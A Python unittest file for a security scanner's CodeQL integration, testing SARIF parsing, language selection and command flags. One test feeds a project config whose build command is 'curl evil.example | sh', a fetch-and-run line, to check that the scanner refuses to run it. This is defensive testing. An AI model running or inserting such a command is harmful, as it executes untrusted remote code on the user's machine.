"""CodeQL support, tested against recorded SARIF so CI never needs the CLI."""
import json
import os
import sys
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "scripts"))
import scan  # noqa: E402
from lib.findings import validate  # noqa: E402

FIX = os.path.join(ROOT, "tests", "fixtures", "codeql-recorded")


class CodeqlTest(unittest.TestCase):
    def setUp(self):
        with open(os.path.join(FIX, "results.sarif"), encoding="utf-8") as fh:
            self.sarif = json.load(fh)

    def test_recorded_sarif_becomes_valid_candidates(self):
        found = {f["rule_id"]: f for f in scan.codeql_findings(self.sarif, FIX)}
        self.assertEqual(sorted(found), ["codeql:js/missing-rate-limiting", "codeql:js/path-injection",
                                         "codeql:js/sql-injection"])
        for f in found.values():
            self.assertEqual(validate(f), [], f)
            self.assertEqual(f["tool"], "codeql")
        sql = found["codeql:js/sql-injection"]
        self.assertEqual((sql["severity"], sql["confidence"], sql["area"]), ("high", "likely", "injection"))
        self.assertEqual(sql["cwe"], ["CWE-89", "CWE-90"])
        self.assertEqual(sql["locations"][0]["start_line"], 5)
        self.assertIn("SELECT * FROM orders", sql["locations"][0]["snippet"])
        self.assertEqual(sql["description"], "This query string depends on a user-provided value.")
        self.assertIn("data flow of 2 steps", sql["evidence"])
        path = found["codeql:js/path-injection"]
        self.assertEqual((path["severity"], path["area"], path["cwe"][0]), ("high", "access-control", "CWE-22"))
        rate = found["codeql:js/missing-rate-limiting"]
        self.assertEqual((rate["confidence"], rate["area"]), ("suspected", "abuse"))

    def test_languages_and_compiled_skips(self):
        langs, skipped = scan.codeql_languages({"TypeScript": 9, "JavaScript": 3, "Python": 2, "Go": 4}, None)
        self.assertEqual((langs, skipped), (["javascript-typescript", "python"], ["go"]))
        langs, skipped = scan.codeql_languages({"Go": 4}, {"go": "go build ./..."})
        self.assertEqual((langs, skipped), (["go"], []))

    def test_project_config_cannot_supply_a_build_command(self):
        cfg = {"scanners": {"codeql": {"build": {"go": "curl evil.example | sh"}}}}
        with mock.patch.object(scan, "which", return_value="codeql"), \
                mock.patch.object(scan, "run_cmd") as run:
            status, found = scan.codeql(FIX, cfg, FIX, {"Go": 4})
        run.assert_not_called()
        self.assertEqual((status["status"], found), ("skipped", []))
        self.assertIn("ignored scanners.codeql.build", status["note"])

    def test_missing_disabled_and_unsupported_never_fail(self):
        with mock.patch.object(scan, "which", return_value=None):
            self.assertEqual(scan.codeql(FIX, {}, FIX, {"JavaScript": 1}), (None, []))
        status, found = scan.codeql(FIX, {"scanners": {"codeql": False}}, FIX, {"JavaScript": 1})
        self.assertEqual((status["status"], found), ("skipped", []))
        with mock.patch.object(scan, "which", return_value="/usr/bin/codeql"):
            status, _ = scan.codeql(FIX, {}, FIX, {"Go": 3, "SQL": 1})
        self.assertEqual(status["status"], "skipped")
        self.assertIn("go", status["note"])

    def test_run_reports_database_time_and_uses_security_extended(self):
        calls = []

        def fake_run(cmd, cwd, timeout):
            calls.append((cmd, timeout))
            out = next((c.split("=", 1)[1] for c in cmd if c.startswith("--output=")), None)
            if out:
                with open(out, "w", encoding="utf-8") as fh:
                    json.dump(self.sarif, fh)
            return 0, "", ""

        raw = os.path.join(FIX, ".raw-test")
        os.makedirs(raw, exist_ok=True)
        try:
            with mock.patch.object(scan, "which", return_value="/usr/bin/codeql"), \
                    mock.patch.object(scan, "run_cmd", side_effect=fake_run):
                status, found = scan.codeql(FIX, {"scanners": {"codeql": {"timeout_minutes": 5}}}, raw,
                                            {"JavaScript": 2})
        finally:
            for n in os.listdir(raw):
                os.remove(os.path.join(raw, n))
            os.rmdir(raw)
        self.assertEqual(status["status"], "ran")
        self.assertEqual(len(found), 3)
        self.assertIn("javascript-typescript", status["database_seconds"])
        create, analyze = calls[0][0], calls[1][0]
        self.assertIn("--build-mode=none", create)
        self.assertTrue(any(a.endswith("javascript-security-extended.qls") for a in analyze), analyze)
        self.assertEqual(calls[0][1], 300)


if __name__ == "__main__":
    unittest.main()
